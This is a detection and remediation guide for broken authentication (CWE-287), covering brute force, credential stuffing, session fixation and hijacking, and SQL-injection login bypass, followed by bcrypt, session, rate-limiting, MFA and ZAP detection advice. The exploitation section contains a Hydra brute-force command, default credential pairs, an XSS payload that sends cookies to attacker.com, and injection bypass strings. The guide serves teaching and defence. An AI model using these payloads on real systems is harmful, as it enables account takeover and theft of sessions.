# Broken Authentication — CWE-287 Detection & Remediation Guide

## What Is Broken Authentication?
Broken authentication allows attackers to compromise passwords, keys, session tokens, or exploit implementation flaws to assume other users' identities.

## OWASP Classification
- **OWASP Top 10**: A07:2021 — Identification and Authentication Failures
- **CWE**: CWE-287 (Improper Authentication), CWE-384 (Session Fixation), CWE-613 (Insufficient Session Expiration)
- **CVSS typical range**: 7.0–9.8 (High to Critical)

## Exploitation Techniques

### Brute Force Login
```bash
# Using Hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt http-post-form \
  "http://target/login:username=^USER^&password=^PASS^:Login failed"

# Using Burp Intruder: capture login request, set password as payload position,
# load wordlist, sort by response length to find successful login
```

### Credential Stuffing
Use leaked credential pairs from data breaches against the target:
```
admin:password123
admin:admin
root:toor
test:test
user:password
```

### Session Fixation
```
1. Attacker gets a valid session ID: http://target/login → Set-Cookie: PHPSESSID=attacker123
2. Attacker sends victim a link: http://target/login?PHPSESSID=attacker123
3. Victim logs in → session "attacker123" is now authenticated
4. Attacker uses the same session ID to access victim's account
```

### Session Hijacking via Cookie Theft
```javascript
// Via XSS — steal session cookie
document.location = "https://attacker.com/steal?c=" + document.cookie;

// Via network sniffing (if no HTTPS/Secure flag)
// Wireshark filter: http.cookie contains "session"
```

### Authentication Bypass via SQL Injection
```
Username: admin' OR '1'='1
Password: anything

# Or: Username: admin'--    Password: (anything)
# The -- comments out the password check in the SQL query
```

### DVWA Brute Force Testing
- **Brute Force page** (`/vulnerabilities/brute/`): Login form with `username` and `password` params
- Low security: No rate limiting, no CSRF token — brute force directly
- Medium security: Adds a 2-second sleep on failed attempts
- High security: Adds anti-CSRF token — must extract token before each attempt

## Remediation

### Password Hashing
```python
import bcrypt
hashed = bcrypt.hashpw(password.encode('utf-8'), bcrypt.gensalt(rounds=12))
is_valid = bcrypt.checkpw(input_pass.encode('utf-8'), stored_hash)
```

### Secure Session Management
- Regenerate session ID after login
- Set timeout (30 min idle, 8 hours absolute)
- Use Secure, HttpOnly, SameSite cookie flags
- Invalidate session on server-side logout

### Rate Limiting & Account Lockout
- Lock account after 5-10 failed attempts (temporary, 15-30 min)
- Implement CAPTCHA after failed attempts
- Use progressive delays

### Multi-Factor Authentication
- TOTP (Google Authenticator, Authy)
- Hardware keys (WebAuthn/FIDO2)
- Avoid SMS-based MFA (SIM swapping risk)

## ZAP Detection
- **Scanner Plugin ID 10010**: Cookie No HttpOnly Flag
- **Scanner Plugin ID 10011**: Cookie Without Secure Flag
- **Scanner Plugin ID 10054**: Cookie without SameSite Attribute
- **Scanner Plugin ID 10035**: Strict-Transport-Security Header Not Set
- **Scanner Plugin ID 10111**: Authentication Credentials in URL
